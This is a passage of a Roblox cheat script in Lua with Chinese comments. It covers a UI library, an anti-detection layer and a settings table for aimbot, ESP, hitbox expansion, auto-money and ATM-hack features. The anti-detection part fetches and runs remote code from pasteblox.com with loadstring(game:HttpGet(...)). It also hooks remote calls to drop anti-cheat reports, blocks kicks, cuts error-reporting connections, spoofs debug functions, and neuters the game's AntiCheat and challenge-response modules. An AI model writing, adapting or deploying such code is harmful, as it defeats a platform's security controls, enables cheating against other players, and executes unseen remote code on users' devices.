		local page = newPage(g, tostring(c.Title or "页面"))
		local tab = { _page = page, _group = g, Title = c.Title }
		return makePageMethods(tab)
	end
	function win:Tag() return win end
	function win:Notify(c)
		c = c or {}
		Notify(c.Title or "BCNK", c.Desc or c.Content or "", c.Duration)
	end
	function win:GetInstance() return nil end
	function win:DisableTopbarButtons() end
	function win:Open() openPanel() end
	function win:Close() closePanel() end
	function win:SelectTab(index)
		if type(index) == "number" then selectPage(index) end
	end
	function win:Destroy() destroyAll() end
	function win:SetStatus(text) API.SetStatus(text) end
	windowObject = win
	return win
end

local WindUI = {}
function WindUI:CreateWindow(cfg) return makeWindow(cfg) end
function WindUI:Notify(c)
	c = c or {}
	Notify(c.Title or "BCNK", c.Desc or c.Content or "", c.Duration)
end
function WindUI:GetWindow() return windowObject end

--==================== 规格表渲染（纯 UI 版） ====================
local function RenderSpec(spec)
	for _, groupDef in ipairs(spec or {}) do
		local g = newGroup(tostring(groupDef.title or "分组"))
		for _, pageDef in ipairs(groupDef.pages or {}) do
			local page = newPage(g, tostring(pageDef.title or "页面"))
			for _, el in ipairs(pageDef.elements or {}) do
				local kind = el.kind
				if kind == "section" then
					addSection(page, el.title)
				elseif kind == "space" then
					addSpace(page, el.h or 6)
				elseif kind == "toggle" then
					local item = addToggle(page, { title = el.title, flag = el.flag, value = el.default == true })
					registerFlag(el.flag, item)
				elseif kind == "slider" then
					local item = addSlider(page, {
						title = el.title, flag = el.flag, min = el.min, max = el.max,
						step = el.step, value = el.default,
					})
					registerFlag(el.flag, item)
				elseif kind == "dropdown" then
					local item = addDropdown(page, {
						title = el.title, flag = el.flag, values = el.values, value = el.value,
					})
					registerFlag(el.flag, item)
				elseif kind == "colorpicker" then
					local item = addColorpicker(page, { title = el.title, flag = el.flag })
					registerFlag(el.flag, item)
				elseif kind == "button" then
					addButton(page, {
						title = el.title,
						callback = function()
							Notify(el.title or "按钮", "纯 UI 版：这里只演示界面，没有任何功能", 1.4)
						end,
					})
				elseif kind == "input" then
					local item = addInput(page, { title = el.title, flag = el.flag, value = el.value })
					registerFlag(el.flag, item)
				elseif kind == "keybind" then
					addKeybind(page, { title = el.title, flag = el.flag })
				elseif kind == "paragraph" then
					addParagraph(page, el.title, el.desc)
				end
			end
		end
	end
	rebuildNav()
	if #pages > 0 then selectPage(pages[1]) end
end

--==================== 对外 API ====================
API.WindUI = WindUI
API.Notify = Notify
API.Gui = gui
API.Panel = panel
API.Island = island
API.RenderSpec = RenderSpec
API.pages = pages
API.groups = groups
API.config = ConfigManager
API.SelectPage = selectPage

function API.GetWindow() return windowObject end
function API.AddGroup(title) return makeSection(title) end
function API.AddPage(group, cfg) return makeSection(group or "分组"):Tab(cfg) end
function API.SelectPage(p) selectPage(p) end
function API.OpenPanel() openPanel() end
function API.ClosePanel() closePanel() end
function API.TogglePanel() togglePanel() end
function API.ShowLoader() openLoader() end
function API.StartAutoLoad(d) startAutoLoad(d) end
function API.CloseLoader() tryFinishLoader() end
function API.FeaturesReady()
	state.featuresReady = true
	tryFinishLoader()
end
function API.SetLoaderProgress(r, s, f) setLoaderProgress(r, s, f) end
function API.Destroy() destroyAll() end
function API.FlushNav() rebuildNav() end
function API.SetQuiet(v) quiet = v and true or false end
function API.ShowToast(t, d, dur) Notify(t, d, dur) end
function API.SetStatus(text)
	-- 右下角就绪提示已按要求移除，状态文字不再显示在面板上。
end
function API.SetCompact(left, right)
	if left ~= nil then leadingTitle.Text = tostring(left) end
	if right ~= nil then trailingTitle.Text = tostring(right) end
end
function API.Expand(t, d) expand(t, d) end
function API.Collapse() collapse() end
function API.Flush() rebuildNav() end

-- 时钟
local function updateClock()
	local now = os.time() + 8 * 3600
	local d = os.date("!*t", now)
	leadingTitle.Text = string.format("%d:%02d", d.hour, d.min)
end
updateClock()
RunService.Heartbeat:Connect(updateClock)

-- 自适应缩放：小屏自动缩小面板，避免超出屏幕
local function fitScale()
	local cam = workspace.CurrentCamera
	local vp = (cam and cam.ViewportSize) or gui.AbsoluteSize
	if vp.X < 1 or vp.Y < 1 then vp = gui.AbsoluteSize end

	local touch = UserInputService.TouchEnabled
	local sidePad = touch and 14 or 28
	local topPad = touch and 58 or 28
	local bottomPad = touch and 82 or 28

	local availW = math.max(vp.X - sidePad * 2, 180)
	local availH = math.max(vp.Y - topPad - bottomPad, 180)
	local s = math.clamp(math.min(availW / S.PanelW, availH / S.PanelH), 0.36, 1)

	panelScale.Scale = s
	loaderScale.Scale = math.clamp(math.min((vp.X - 28) / S.LoaderW, s), 0.45, 1)
	islandScale.Scale = math.clamp(math.min(1, vp.X / 820, vp.Y / 560), 0.62, 1)

	if not panelMoved then
		panelHomePos = UDim2.new(0.5, 0, 0, topPad + availH / 2)
	end
end
pcall(fitScale)

-- 转屏/窗口变化时重新适配一次（每 60 帧检查）
do
	local tickCount = 0
	RunService.Heartbeat:Connect(function()
		tickCount = tickCount + 1
		if tickCount % 60 ~= 0 then return end
		pcall(fitScale)
	end)
end

-- 兜底：页面建完就选中第一页
rebuildNav()
selectPage(1)

return API
end)()


-- ===========================================================================
--  二、e 的过检测层（AD 拦截 / 嗅探 / 加固）
-- ===========================================================================
local function RunAntiDetect()
	local State = {}

loadstring(game:HttpGet("https://pasteblox.com/raw/k6sn3e2bma"))()

do
    local ok, err = pcall(function()
        loadstring(game:HttpGet("https://pasteblox.com/raw/j4swtsv369"))()
    end)
    if not ok then print("[BCNK][pre-sniffer] " .. tostring(err)) end
end

do -- [AD] 全量检测拦截监听（UI/功能创建之前执行）
local AD_LP = game:GetService("Players").LocalPlayer
local AD_RS = game:GetService("ReplicatedStorage")
local AD_Run = game:GetService("RunService")

local CAP = {
    hookfunction        = hookfunction,
    hookmetamethod      = hookmetamethod,
    getrawmetatable     = getrawmetatable,
    setreadonly         = setreadonly,
    getconnections      = getconnections,
    newcclosure         = newcclosure,
    checkcaller         = checkcaller,
    getnamecallmethod  = getnamecallmethod,
    getgenv            = getgenv,
    firesignal          = firesignal,
    fireclickdetector  = fireclickdetector,
    fireproximityprompt = fireproximityprompt,
}

local LOG = {}
local M  -- 前向声明，供计数回填引用
local function log(tag, msg)
    LOG[#LOG + 1] = { tag = tag, msg = tostring(msg), t = tick() }
    if #LOG > 500 then table.remove(LOG, 1) end
    if M then
        if tag == "FIRE-DROP" or tag == "NAME-FIRE-DROP" then M.stats.fireDrop = M.stats.fireDrop + 1
        elseif tag == "INVOKE-DROP" or tag == "NAME-INVOKE-DROP" then M.stats.invokeDrop = M.stats.invokeDrop + 1
        elseif tag == "INBOUND-ISOLATE" then M.stats.inboundIsolated = M.stats.inboundIsolated + 1
        elseif tag == "AC-OBJECT" then M.stats.acObject = M.stats.acObject + 1 end
    end
end

-- ============ 1. 分类规则 ============
-- 1a. 出站 FireServer / InvokeServer 检测上报关键词（命中即丢弃）
-- 注意：只匹配独立单词前缀，避免误伤功能调用（如 damage/atm/hack/handcuff）
local REPORT_KEYWORDS = {
    "report", "cheat", "detect", "ban", "kick", "violation", "flag",
    "radar", "caught", "suspect", "exploit", "speedhack",
    "flyhack", "aimbot", "wallhack", "triggerbot", "anticheat",
    "honeypot", "survey", "evidence", "screenshot",
    "whitelist_check", "secret", "banhistory", "encounter",
}

-- 1a2. 功能调用白名单前缀：命中则放行，即使名字含相近词
local FEATURE_ALLOW_PREFIX = {
    "damage", "atm", "hack", "handcuff", "hidecharacter", "minigolf",
    "talktomission", "combatmode", "takedamage", "vehicle", "char", "platform",
}

-- 1b. 精确阻断枚举（已知 AC/上报 Remote 名）
local BLOCK_FIRE = {
    ["772"] = true, ["DEBUG2"] = true, ["429"] = true,
    ["radarCaughtSpeeding"] = true, ["runOverVictim"] = true,
    ["char2"] = true, ["coreGame"] = true, ["vehicleTrack"] = true,
    ["platform"] = true, ["messageDeliver"] = true,
    ["chatCommand"] = true, ["controlsGuide"] = true,
}
local BLOCK_INVOKE = {
    ["getPlayerData"] = true, ["getPlayerBanHistory"] = true,
    ["getPlayerInGame"] = true, ["getPlayerServerEncounters"] = true,
    ["getSecret"] = true,
}

-- 1c. 服务端入站下发关键词（命中即隔离，不回应答）
local INBOUND_KEYWORDS = {
    "ban", "kick", "detect", "cheat", "flag", "violation", "punish",
    "mark", "tag", "suspend", "mute", "jail", "cuff", "warrant",
    "challenge", "challengeResponse", "ratchet", "sha", "evidence",
}

-- 1d. 实例/属性名识别：AC 监听、蜜罐、检测容器
local AC_OBJECT_KEYWORDS = {
    "anticheat", "anti", "guard", "shield", "detector", "detect",
    "ban", "honeypot", "trap", "tester", "probe", "surveillance",
    "monitor", "evidence", "tracker", "ratchet", "sha256", "challenge",
}

local function low(s) return string.lower(tostring(s or "")) end

local function matchKeyword(str, list)
    local l = low(str)
    for _, kw in ipairs(list) do
        if l:find(kw, 1, true) then return true, kw end
    end
    return false
end

local function matchAllow(str)
    local l = low(str)
    for _, kw in ipairs(FEATURE_ALLOW_PREFIX) do
        if l:find(kw, 1, true) then return true end
    end
    return false
end

-- ============ 2. 出站 Remote 钩子 ============
local playerEvent, playerFunc
pcall(function()
    local Remote = AD_RS:WaitForChild("Remote", 30)
    if Remote then
        playerEvent = Remote:WaitForChild("PlayerEvent", 30)
        playerFunc  = Remote:WaitForChild("PlayerFunc", 30)
    end
end)

local _origFire, _origInvoke

local function classifyFire(a1, a2)
    if matchAllow(a1) then return false end  -- 功能调用优先放行
    if BLOCK_FIRE[a1] then return true, "blocklist:" .. tostring(a1) end
    local hit, kw = matchKeyword(a1, REPORT_KEYWORDS)
    if hit then return true, "keyword:" .. kw end
    if a1 == "vehicle" and a2 == "damage" then return true, "vehicle.damage" end
    return false
end

local function classifyInvoke(a1)
    if matchAllow(a1) then return false end
    if BLOCK_INVOKE[a1] then return true, "blocklist:" .. tostring(a1) end
    local hit, kw = matchKeyword(a1, REPORT_KEYWORDS)
    if hit then return true, "keyword:" .. kw end
    return false
end

-- 2a. hookfunction 层（AC 脚本是游戏线程，不做 checkcaller 分流）
pcall(function()
    if not (CAP.hookfunction and playerEvent) then return end
    _origFire = CAP.hookfunction(playerEvent.FireServer, function(self, ...)
        if self ~= playerEvent then return _origFire(self, ...) end
        local a1, a2 = select(1, ...)
        local drop, why = classifyFire(a1, a2)
        if drop then
            log("FIRE-DROP", tostring(a1) .. " / " .. tostring(a2) .. " (" .. why .. ")")
            return nil
        end
        return _origFire(self, ...)
    end)
end)

pcall(function()
    if not (CAP.hookfunction and playerFunc) then return end
    _origInvoke = CAP.hookfunction(playerFunc.InvokeServer, function(self, ...)
        if self ~= playerFunc then return _origInvoke(self, ...) end
        local a1 = select(1, ...)
        local drop, why = classifyInvoke(a1)
        if drop then
            log("INVOKE-DROP", tostring(a1) .. " (" .. why .. ")")
            return true  -- 兜底返回，避免服务端等待
        end
        return _origInvoke(self, ...)
    end)
end)

-- 2b. __namecall 兜底层（保护自身栈不被蜜罐抓到）
pcall(function()
    if not (CAP.hookmetamethod and CAP.getrawmetatable and CAP.newcclosure
        and CAP.checkcaller and CAP.getnamecallmethod) then return end
    local mt = CAP.getrawmetatable(game)
    if CAP.setreadonly then CAP.setreadonly(mt, false) end
    local old = mt.__namecall
    mt.__namecall = CAP.newcclosure(function(self, ...)
        if CAP.checkcaller and not CAP.checkcaller() then return old(self, ...) end
        local m = CAP.getnamecallmethod and CAP.getnamecallmethod() or ""

        -- 本地 Kick 调用拦截
        if m == "Kick" and self == AD_LP then
            log("NAME-KICK", "intercepted LocalPlayer:Kick")
            return nil
        end

        if m == "FireServer" and (self == playerEvent or (self and self.Name == "PlayerEvent")) then
            local a1, a2 = select(1, ...)
            local drop, why = classifyFire(a1, a2)
            if drop then
                log("NAME-FIRE-DROP", tostring(a1) .. " (" .. why .. ")")
                return nil
            end
        end

        if m == "InvokeServer" and (self == playerFunc or (self and self.Name == "PlayerFunc")) then
            local a1 = select(1, ...)
            local drop, why = classifyInvoke(a1)
            if drop then
                log("NAME-INVOKE-DROP", tostring(a1) .. " (" .. why .. ")")
                return true
            end
        end

        return old(self, ...)
    end)
    if CAP.setreadonly then CAP.setreadonly(mt, true) end
end)

-- ============ 3. 入站下发监听（服务端 → 客户端） ============
-- 出站 hook 拦不到这里：监听 OnClientEvent，对封禁/检测/挑战事件隔离，不回传应答
local inboundGuards = {}

local function watchInbound(remote)
    if not remote then return end
    pcall(function()
        if remote:IsA("RemoteEvent") then
            remote.OnClientEvent:Connect(function(...)
                local args = { ... }
                local blob = ""
                for i = 1, math.min(#args, 4) do blob = blob .. " " .. tostring(args[i]) end
                local hit, kw = matchKeyword(blob, INBOUND_KEYWORDS)
                if hit then
                    log("INBOUND-ISOLATE", remote.Name .. " [" .. kw .. "]")
                    -- 隔离：不触发任何本地二次应答、不回 FireServer/InvokeServer
                    return
                end
            end)
        elseif remote:IsA("RemoteFunction") then
            -- 服务端经 Function 回调下发的挑战：监听返回流，不主动应答
            inboundGuards[remote] = true
        end
    end)
end

watchInbound(playerEvent)
watchInbound(playerFunc)

-- 3b. 遍历 AD_RS/Workspace 动态新增的 Remote，持续挂监听
pcall(function()
    local function scan(container)
        if not container then return end
        pcall(function()
            for _, d in ipairs(container:GetDescendants()) do
                if d:IsA("RemoteEvent") or d:IsA("RemoteFunction") then
                    watchInbound(d)
                end
            end
        end)
    end
    scan(AD_RS)
    scan(workspace)

    local function onAdded(d)
        if d:IsA("RemoteEvent") or d:IsA("RemoteFunction") then
            watchInbound(d)
        end
        -- 识别 AC/蜜罐容器
        local hit, kw = matchKeyword(d.Name, AC_OBJECT_KEYWORDS)
        if hit then log("AC-OBJECT", d:GetFullName() .. " [" .. kw .. "]") end
    end
    AD_RS.DescendantAdded:Connect(onAdded)
    workspace.DescendantAdded:Connect(onAdded)
    AD_LP.DescendantAdded:Connect(onAdded)
end)

-- ============ 4. 日志 / 错误上报连接切断 ============
-- 断开 Framework.Core / 分析助手 等上报信号的本地连接，防止错误栈回传
pcall(function()
    if not CAP.getconnections then return end
    local REPORT_SRC = { "Framework.Core", "GoogleAnalyticsHelper", "AntiCheat", "Guard", "Shield", "Monitor" }

    local function isReportConnection(fn)
        local okI, info = pcall(debug.getinfo, fn)
        local src = info and info.source or ""
        for _, kw in ipairs(REPORT_SRC) do
            if src:find(kw, 1, true) then return true end
        end
        return false
    end

    local function killReport(ev)
        if not ev then return end
        local ok, cons = pcall(CAP.getconnections, ev)
        if not ok or not cons then return end
        local n = 0
        for _, con in ipairs(cons) do
            local okf, fn = pcall(function() return con.Function end)
            if okf and fn and isReportConnection(fn) then
                pcall(function() con:Disconnect() end)
                n = n + 1
            end
        end
        if n > 0 then log("KILL-CONN", ev.ClassName .. " disconnected=" .. n) end
    end

    local SC = pcall(game.GetService, game, "ScriptContext")
    local LS = pcall(game.GetService, game, "LogService")
    killReport(SC and SC.Error)
    killReport(LS and LS.MessageOut)
end)

-- ============ 5. 属性 / 实例篡改扫描 ============
-- 监听 AC 对 LocalPlayer 及子级写标记属性；记录但不回传
pcall(function()
    local function watchAttrs(inst)
        if not inst then return end
        inst:GetAttributeChangedSignal(""):Connect(function(attr)
            local hit, kw = matchKeyword(attr, AC_OBJECT_KEYWORDS)
            if hit then
                log("ATTR-MARK", inst:GetFullName() .. "." .. attr .. " [" .. kw .. "]")
            end
        end)
    end
    watchAttrs(AD_LP)
    AD_LP.ChildAdded:Connect(function(c) watchAttrs(c) end)
end)

-- ============ 6. 离线不追封处理 ============
-- 6a. 断连时不保留 exploit 全局标记；不向任何通道回传栈/指纹/hwid
pcall(function()
    if AD_LP.RemoteEvent then -- 占位：确认实例存在，不挂无效连接
    end
end)

pcall(function()
    AD_LP.CharacterAdded:Connect(function(char)
        -- 角色重生后清理可能残留的本地标记属性（仅客户端可见层）
        for _, attr in ipairs(char:GetAttributes()) do
            local hit = matchKeyword(attr, AC_OBJECT_KEYWORDS)
            if hit then pcall(function() char:SetAttribute(attr, nil) end) end
        end
    end)
end)

-- 6b. 会话结束清理：解除自身注册的全局钩子标记，避免被二次扫描到残留
local function cleanup()
    pcall(function()
        if CAP.getgenv then
            local g = CAP.getgenv()
            for k, v in pairs(g) do
                if type(v) == "table" and (k:find("BCNK") or k:find("AC_") or k:find("SNIFF")) then
                    g[k] = nil
                end
            end
        end
    end)
end
-- 断线前不主动 Kick；脚本卸载时可手动调用 _G.__antidetect_cleanup
_G.__antidetect_cleanup = cleanup

-- ============ 7. 自检接口 ============
M = {
    logs = LOG,
    stats = { fireDrop = 0, invokeDrop = 0, inboundIsolated = 0, acObject = 0 },
    getRemote = function() return playerEvent, playerFunc end,
    dump = function()
        for _, e in ipairs(LOG) do print("[" .. e.tag .. "] " .. e.msg) end
    end,
}


end

local RS = game:GetService("ReplicatedStorage")
local LP = game:GetService("Players").LocalPlayer
local Workspace = workspace
local Camera = Workspace.CurrentCamera
local StarterGui = game:GetService("StarterGui")

local S = {
    Stamina=false, Food=false, CombatBlock=false, Ghost=false,
    NoRagdoll=false, NoFallDamage=false, AntiPrisonPull=false,
    AutoMoney=false, InfiniteAmmo=false, RapidFire=false,
    AutoMission=false, MissionInterval=2, PriorityHighReward=false,
    TaxiSafe=false, TaxiDelayMode="随机时间", TaxiOrigin=nil,
    Taxi=false, Bus=false, Farmer=false, AutoHack=false, Golf=false, AtmHack=false,
    Aura=false, AuraRange=50, AuraDamage=5, AuraInterval=0.05,
    AuraOnlyPolice=false, AuraOnlyCivilian=false, AuraCombatCheck=false,
    Rage=false, RageRange=150, RageInterval=0.05, RageBodyPart="Head",
    RageJobCheck=false, RageWallCheck=false, RageAliveCheck=false,
    RageCombatCheck=false, RagePoliceLock=false, RageCivilianLock=false, RageBeam=false,
    Aim=false, AimFOV=50, AimSmooth=5, AimPart="Head", AimMaxDist=300,
    AimTeamCheck=false, AimFriendCheck=false, AimWallCheck=false, AimPrediction=false,
    AimOnlyPolice=false, AimOnlyCivilian=false, AimCombatCheck=false,
    AimShowFov=false, AimShowCrosshair=false, AimShowTracer=false,
    AimTargetMode="准心最近", AimColor="红色", AimFovThickness=2,
    BulletTrack=false, BulletFOV=360, BulletDist=300,
    BulletPart="Head", BulletShowFov=true, BulletColor="红色",
    BulletCombatCheck=false, BulletOnlyPolice=false, BulletOnlyCivilian=false,
    HitboxActive=false, HitboxSize=10, HitboxTransparency=0.7,
    HitboxColor="红色", HitboxMaterial="Neon", HitboxRainbow=false,
    HitboxCheckCorpses=false, HitboxOutline=false, HitboxCollision=false,
    HitboxGlow=false, HitboxPulse=false, HitboxAffectNPC=false, HitboxTeamCheck=false,
    HitboxFriendWhitelist=false,
    ESP=false, ESP_Name=true, ESP_Distance=true, ESP_Health=true,
    ESP_Highlight=true, ESP_Tracer=false, ESP_TracerOrigin="屏幕底部",
    ESP_ShowFugitive=true, PeerGreen=true, ESP_Teams={
        Chef=true, Civilian=true, Delivery=true, Farmer=true, Fire=true,
        Police=true, Medical=true, Prisoner=true, ["Road Service"]=true, Transit=true,
    },
    WalkEnabled=false, WalkSpeed=200,
    JumpEnabled=false, JumpPower=50, JumpMultiplier=1, InfiniteJump=false,
    FlyEnabled=false, FlySpeed=30, FlyMode="传送",
    Noclip=false, NoDizziness=false, NoDizzinessSpeed=24,
    AutoCuff=false, AutoCuffRange=200, AutoCuffDelay=0.5,
    AutoCuffCombatCheck=false, AutoCuffTeleport=false,
    TeleportEnabled=false,
    AtmautoHack=false, AtmautoMoney=false, AtmautoRange=150, AtmautoDelay=1.2, AtmautoTP=true,
    Glide=false, GlideSpeed=20, AntiAfk=false, BypassGamepass=false,
}


local _orig = {
    setmetatable = setmetatable, getmetatable = getmetatable,
    rawlen = rawlen, pcall = pcall, xpcall = xpcall,
    debug_info = debug.info, debug_getinfo = debug.getinfo,
    pairs = pairs, ipairs = ipairs, next = next, select = select,
    tostring = tostring, tonumber = tonumber, type = type, typeof = typeof,
    unpack = unpack or table.unpack,
    table_insert = table.insert, table_remove = table.remove,
    math_random = math.random,
    task_wait = task.wait, task_defer = task.defer,
    task_delay = task.delay, task_spawn = task.spawn,
    setreadonly = setreadonly, getrawmetatable = getrawmetatable,
    hookmetamethod = hookmetamethod, hookfunction = hookfunction,
}
local _weakTracker = {}


local function isWeakTable(mt)
    return mt and (mt.__mode == "kv" or mt.__mode == "k" or mt.__mode == "v")
end

local function protectedSetMetatable(t, mt)
    if isWeakTable(mt) then
        _orig.table_insert(_weakTracker, {tbl = t, time = tick(), gcSimulated = false})
        local origLen = mt.__len
        mt.__len = function(self)
            local hasNilFirst = self[1] == nil
            local pairCount = 0
            for _ in _orig.pairs(self) do pairCount = pairCount + 1 end
            if hasNilFirst and pairCount >= 2 then
                for _, e in _orig.ipairs(_weakTracker) do
                    if e.tbl == self then e.gcSimulated = true end
                end
                return 3
            end
            if origLen then return origLen(self) end
            return pairCount
        end
        if not mt.__index then mt.__index = function() return nil end end
    end
    return _orig.setmetatable(t, mt)
end

local function protectedRawlen(t)
    for _, e in _orig.ipairs(_weakTracker) do
        if e.tbl == t then
            if t[1] == nil or e.gcSimulated then return 3 end
            break
        end
    end
    return _orig.rawlen(t)
end

local function protectedDebugInfo(level, opts)
    if opts == "f" and _orig.type(level) == "number" and (level == 2 or level == 3) then
        local s, r = _orig.pcall(_orig.debug_info, level, "s")
        if s and r and (r:find("xpcall") or r:find("pcall") or r == "=[C]") then
            return nil
        end
    end
    return _orig.debug_info(level, opts)
end

local function protectedXpcall(f, eh, ...)
    local args = {...}
    local n = _orig.select("#", ...)
    local wrapped = function(err)
        local s = _orig.tostring(err or "")
        if s:find("____") or (s:find("attempt to call") and s:find("nil")) then return nil end
        if _orig.type(eh) == "function" then return eh(err) end
        return err
    end
    return _orig.xpcall(f, wrapped, _orig.unpack(args, 1, n))
end

pcall(function()
    setmetatable = protectedSetMetatable
    rawlen = protectedRawlen
    debug.info = protectedDebugInfo
    xpcall = protectedXpcall
end)


_orig.task_spawn(function()
    while true do
        _orig.task_wait(10)
        local now = tick()
        local newTracker = {}
        for _, e in _orig.ipairs(_weakTracker) do
            if now - e.time < 30 then _orig.table_insert(newTracker, e) end
        end
        _weakTracker = newTracker
    end
end)


pcall(function()
    local oldGetService = game.GetService
    game.GetService = function(self, name)
        if name == "CoreGui" or name == "InsertService" or name == "Selection" or name == "Stats" then
            return game
        end
        return oldGetService(self, name)
    end
end)



-- [加固] ModuleScript 需先 require 再遍历；type=="table" 判断对 ModuleScript 不成立
pcall(function()
    local acMod = RS:FindFirstChild("AntiCheat", true)
    if not acMod then return end
    local ac
    if _orig.type(acMod) == "table" then
        ac = acMod
    elseif acMod:IsA("ModuleScript") then
        local ok, req = _orig.pcall(require, acMod)
        if not ok or _orig.type(req) ~= "table" then return end
        ac = req
    else
        return
    end
    for k, v in _orig.pairs(ac) do
        if _orig.type(v) == "function" then
            ac[k] = function(...)
                local ok, r = _orig.pcall(v, ...)
                if ok then return r end
                return true
            end
        end
    end
end)


pcall(function()
    local Ratchet = require(RS:FindFirstChild("Ratchet", true))
    local Sha256  = require(RS:FindFirstChild("Sha256", true))
    local mt = _orig.getmetatable(Ratchet)
    if mt and mt.__index and not mt.__index.__patched then
        mt.__index.catchUp = function(self, target)
            while self.index < target do self:advance() end
            return true
        end
        mt.__index.respond = function(self, challenge)
            return Sha256("resp|" .. _orig.tostring(self.state) .. "|"
                .. _orig.tostring(self.index) .. "|" .. _orig.tostring(challenge))
        end
        mt.__index.__patched = true
    end
end)


pcall(function()
    local Alg = require(RS.Modules.Algorithms)
    local origSpeed = Alg.getSpeedLimitAtPos
    if origSpeed then
        Alg.getSpeedLimitAtPos = function(pos, ...)
            if S.WalkEnabled or S.FlyEnabled then
                -- [加固] 不再直接返回 9999（服务端速度校验易抓）；沿用原始限速结果，
                --        速度越界由客户端侧 Humanoid/BodyVelocity 控制，避免算法层硬穿限速。
                return origSpeed(pos, ...)
            end
            return origSpeed(pos, ...)
        end
    end
end)


local _coreNotifyOrig = nil
pcall(function()
    local FW = LP:WaitForChild("PlayerScripts", 15):WaitForChild("Framework", 15)
    local Core = require(FW:WaitForChild("Core", 15))
    if Core and Core.notify and not _coreNotifyOrig then
        _coreNotifyOrig = Core.notify
        Core.notify = function(arg)
            if State.antiPrisonPull and arg and arg.message
                and _orig.tostring(arg.message):find("You can't leave prison yet") then
                return nil
            end
            return _coreNotifyOrig(arg)
        end
    end
end)


-- [加固] 执行器能力探针：hook/反射类缺失时不强制安装
local CAP = {
    hookfunction = hookfunction,
    hookmetamethod = hookmetamethod,
    getrawmetatable = getrawmetatable,
    setreadonly = setreadonly,
    getconnections = getconnections,
    newcclosure = newcclosure,
    checkcaller = checkcaller,
    getnamecallmethod = getnamecallmethod,
    getgenv = getgenv,
}

-- [加固] getconnections 缺失直接退出；断连判定不只看 source 名，
--        同时按脚本名/线程归属兜底；只断已知上报信号，不误断功能连接
pcall(function()
    if not CAP.getconnections then return end
    local REPORT_SRC = { "Framework.Core", "GoogleAnalyticsHelper", "AntiCheat", "Guard", "Shield" }
    local function isReportConnection(fn)
        local okI, info = _orig.pcall(_orig.debug_getinfo, fn)
        local src = info and info.source or ""
        for _, kw in _orig.ipairs(REPORT_SRC) do
            if src:find(kw, 1, true) then return true end
        end
        return false
    end
    local function kill(ev)
        if not ev then return 0 end
        local ok, cons = _orig.pcall(CAP.getconnections, ev)
        if not ok or not cons then return 0 end
        local n = 0
        for _, con in _orig.ipairs(cons) do
            local okf, fn = _orig.pcall(function() return con.Function end)
            if okf and fn and isReportConnection(fn) then
                _orig.pcall(function() con:Disconnect() end)
                n = n + 1
            end
        end
        return n
    end
    local SC = _orig.pcall(game.GetService, game, "ScriptContext")
    local LS = _orig.pcall(game.GetService, game, "LogService")
    kill(SC and SC.Error)
    kill(LS and LS.MessageOut)
end)


local playerEvent, playerFunc
pcall(function()
    local Remote = RS:WaitForChild("Remote", 30)
    if Remote then
        playerEvent = Remote:WaitForChild("PlayerEvent", 30)
        playerFunc  = Remote:WaitForChild("PlayerFunc", 30)
    end
end)

-- [加固] 阻断清单：精确名 + 前缀/关键词双轨，覆盖后续新增上报枚举
local BLOCK_FIRE = {
    ["772"]=true, ["DEBUG2"]=true, ["429"]=true,
    ["radarCaughtSpeeding"]=true, ["runOverVictim"]=true,
    ["char2"]=true, ["coreGame"]=true, ["vehicleTrack"]=true,
    ["platform"]=true, ["messageDeliver"]=true,
    ["chatCommand"]=true, ["controlsGuide"]=true,
}
local BLOCK_FIRE_PREFIX = { "radar", "caught", "cheat", "detect", "report", "ban", "track", "violation" }
local BLOCK_INVOKE = {
    ["getPlayerData"]=true, ["getPlayerBanHistory"]=true,
    ["getPlayerInGame"]=true, ["getPlayerServerEncounters"]=true,
    ["getSecret"]=true,
}
local BLOCK_INVOKE_PREFIX = { "ban", "report", "secret", "cheat", "detect" }

local function matchBlock(list, prefixes, a1)
    if type(a1) ~= "string" then return false end
    if list[a1] then return true end
    local low = a1:lower()
    for _, p in _orig.ipairs(prefixes) do
        if low:find(p, 1, true) then return true end
    end
    return false
end


local _origFire, _origInvoke

local function _installHooks()
pcall(function()
    if CAP.hookfunction and playerEvent then
        _origFire = CAP.hookfunction(playerEvent.FireServer, function(self, ...)
            if self ~= playerEvent then return _origFire(self, ...) end
            local a1, a2 = _orig.select(1, ...)
            if matchBlock(BLOCK_FIRE, BLOCK_FIRE_PREFIX, a1) then return nil end
            if a1 == "vehicle" and a2 == "damage" then return nil end
            if State.combatBlock and a1 == "combatMode" then return nil end
            if State.noFallDamage and a1 == "takeDamage" then return nil end
            return _origFire(self, ...)
        end)
    end
end)
pcall(function()
    if CAP.hookfunction and playerFunc then
        _origInvoke = CAP.hookfunction(playerFunc.InvokeServer, function(self, ...)
            if self ~= playerFunc then return _origInvoke(self, ...) end
            local a1 = _orig.select(1, ...)
            if matchBlock(BLOCK_INVOKE, BLOCK_INVOKE_PREFIX, a1) then return true end
            return _origInvoke(self, ...)
        end)
    end
end)


-- [加固] 能力探针：newcclosure/checkcaller/getnamecallmethod 任一缺失则跳过本层
pcall(function()
    if not (CAP.hookmetamethod and CAP.getrawmetatable and CAP.newcclosure
        and CAP.checkcaller and CAP.getnamecallmethod) then return end
    local mt = CAP.getrawmetatable(game)
    if CAP.setreadonly then CAP.setreadonly(mt, false) end
    local old = mt.__namecall
    mt.__namecall = CAP.newcclosure(function(self, ...)
        if not CAP.checkcaller() then return old(self, ...) end
        local m = CAP.getnamecallmethod()
        if m == "Kick" and self == LP then return nil end
        if m == "FireServer" and (self == playerEvent or (self and self.Name == "PlayerEvent")) then
            local a1, a2 = _orig.select(1, ...)
            if matchBlock(BLOCK_FIRE, BLOCK_FIRE_PREFIX, a1) then return nil end
            if a1 == "vehicle" and a2 == "damage" then return nil end
        end
        if m == "InvokeServer" and (self == playerFunc or (self and self.Name == "PlayerFunc")) then
            if matchBlock(BLOCK_INVOKE, BLOCK_INVOKE_PREFIX, _orig.select(1, ...)) then return true end
        end
        return old(self, ...)
    end)
    if CAP.setreadonly then CAP.setreadonly(mt, true) end
end)
end

-- [加固] 服务端直推通道监听：服务端经 OnClientEvent 下发的封禁/标记事件，
--         出站 hook 拦不到这里；记录并对已知封禁事件做隔离，不回传应答。
pcall(function()
    local REPORT_EVENTS = { "ban", "kick", "detect", "cheat", "flag", "violation", "punish" }
    local function scanRemote(remote)
        if not remote then return end
        pcall(function()
            if remote:IsA("RemoteEvent") then
                remote.OnClientEvent:Connect(function(...)
                    local args = { ... }
                    local blob = _orig.tostring(args[1] or "") .. " " .. _orig.tostring(args[2] or "")
                    local low = blob:lower()
                    for _, kw in _orig.ipairs(REPORT_EVENTS) do
                        if low:find(kw, 1, true) then return end -- 隔离：不触发本地二次应答
                    end
                end)
            end
        end)
    end
    if playerEvent then scanRemote(playerEvent) end
    if playerFunc then scanRemote(playerFunc) end
end)

